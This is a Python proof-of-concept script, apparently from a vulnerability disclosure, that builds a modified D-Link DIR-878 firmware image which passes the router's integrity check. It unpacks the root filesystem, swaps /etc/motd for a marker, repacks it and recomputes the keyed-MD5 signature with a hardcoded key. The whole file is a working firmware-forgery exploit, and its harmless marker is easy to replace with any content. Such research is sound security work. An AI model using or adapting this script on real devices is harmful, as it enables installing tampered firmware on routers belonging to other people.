#!/usr/bin/env python3
"""B12-05 PoC, optional step: build a complete, bootable, MODIFIED DIR-878 (RU) 4.0.1 image
that passes the device's d_firmware_check().

  official.bin --[unsquashfs]--> rootfs/ --[edit /etc/motd]--> rootfs_mod/
      --[mksquashfs xz, same slot size]--> new squashfs
      --> official[0:0x1B0000] + new squashfs (zero padded to 0x79038e) + official trailer
      --> keyed-MD5 digest recomputed with the PUBLIC key  --> forged_rootfs.bin

Needs unsquashfs + mksquashfs on PATH.  usage: repack.py <official.bin> <work_dir>
"""
import binascii
import hashlib
import os
import re
import shutil
import subprocess
import sys

KEY_HEX = "722104761f554b26aa518027d91de2b0"
MAGIC = b"\x00\xc0\xff\xee"
SQFS_OFF = 0x1B0000
SQFS_SIZE = 0x79038E
MARKER = b"B12-05 PoC marker: this rootfs was modified by an attacker and re-signed with the public key.\n"
PERM = {"r": 4, "w": 2, "x": 1}


def sign(buf: bytearray) -> None:
    n = len(buf)
    h = hashlib.md5()
    h.update(binascii.unhexlify(KEY_HEX))
    h.update(bytes(buf[: n - 20]))
    buf[n - 20 : n - 4] = h.digest()
    buf[n - 4 :] = MAGIC


def mode_of(perm: str) -> int:
    m = 0
    for i in range(3):
        for j, c in enumerate("rwx"):
            if perm[1 + i * 3 + j] != "-":
                m |= PERM[c] << (6 - 3 * i)
    return m


def main() -> None:
    src, work = sys.argv[1], sys.argv[2]
    os.chdir(work)
    official = open(src, "rb").read()
    assert len(official) == 9700288 and official[-4:] == MAGIC

    # 1) device nodes of the original image (unsquashfs as non-root cannot create them)
    listing = subprocess.run(["unsquashfs", "-ll", "rootfs.sqfs"], capture_output=True, text=True, check=True).stdout
    pseudo = []
    for line in listing.splitlines():
        m = re.match(r"^([bcdlps-][rwxSsTt-]{9})\s+\S+\s+(\d+),\s*(\d+)\s+\d{4}-\d\d-\d\d\s+\d\d:\d\d\s+squashfs-root/(.*)$", line)
        if m and m.group(1)[0] in "bc" and not os.path.lexists(os.path.join("rootfs", m.group(4))):
            pseudo.append(f"{m.group(4)} {m.group(1)[0]} {mode_of(m.group(1)):o} 0 0 {m.group(2)} {m.group(3)}")
    print(f"device nodes re-added via pseudo-file definitions: {len(pseudo)}")
    open("pseudo.txt", "w").write("\n".join(pseudo) + "\n")

    # 2) modified rootfs: only /etc/motd is replaced by the marker
    shutil.rmtree("rootfs_mod", ignore_errors=True)
    shutil.copytree("rootfs", "rootfs_mod", symlinks=True)
    open("rootfs_mod/etc/motd", "wb").write(MARKER)

    # 3) repack into the same slot size
    if os.path.exists("rootfs_mod.sqfs"):
        os.remove("rootfs_mod.sqfs")
    subprocess.run(["mksquashfs", "rootfs_mod", "rootfs_mod.sqfs", "-comp", "xz", "-b", "524288",
                    "-Xdict-size", "100%", "-all-root", "-noappend", "-no-xattrs", "-no-exports",
                    "-pf", "pseudo.txt", "-mkfs-time", "1591378366", "-processors", "2"],
                   check=True, stdout=subprocess.DEVNULL)
    sqfs = open("rootfs_mod.sqfs", "rb").read()
    bytes_used = int.from_bytes(sqfs[40:48], "little")      # squashfs superblock s_bytes_used
    sqfs = sqfs[:bytes_used]
    print(f"repacked squashfs: {len(sqfs)} bytes (slot {SQFS_SIZE} bytes, margin {SQFS_SIZE - len(sqfs)})")
    assert len(sqfs) <= SQFS_SIZE, "repacked squashfs does not fit the original slot"
    sqfs += b"\0" * (SQFS_SIZE - len(sqfs))

    # 4) reassemble: kernel uImage (untouched) + new rootfs + original chunk table / DM tag, re-signed
    image = bytearray(official[:SQFS_OFF] + sqfs + official[SQFS_OFF + SQFS_SIZE:])
    assert len(image) == len(official)
    sign(image)
    open("forged_rootfs.bin", "wb").write(bytes(image))
    print("forged_rootfs.bin", len(image), "sha256", hashlib.sha256(bytes(image)).hexdigest(),
          "trailer", bytes(image[-20:-4]).hex(), "magic", bytes(image[-4:]).hex())


if __name__ == "__main__":
    main()
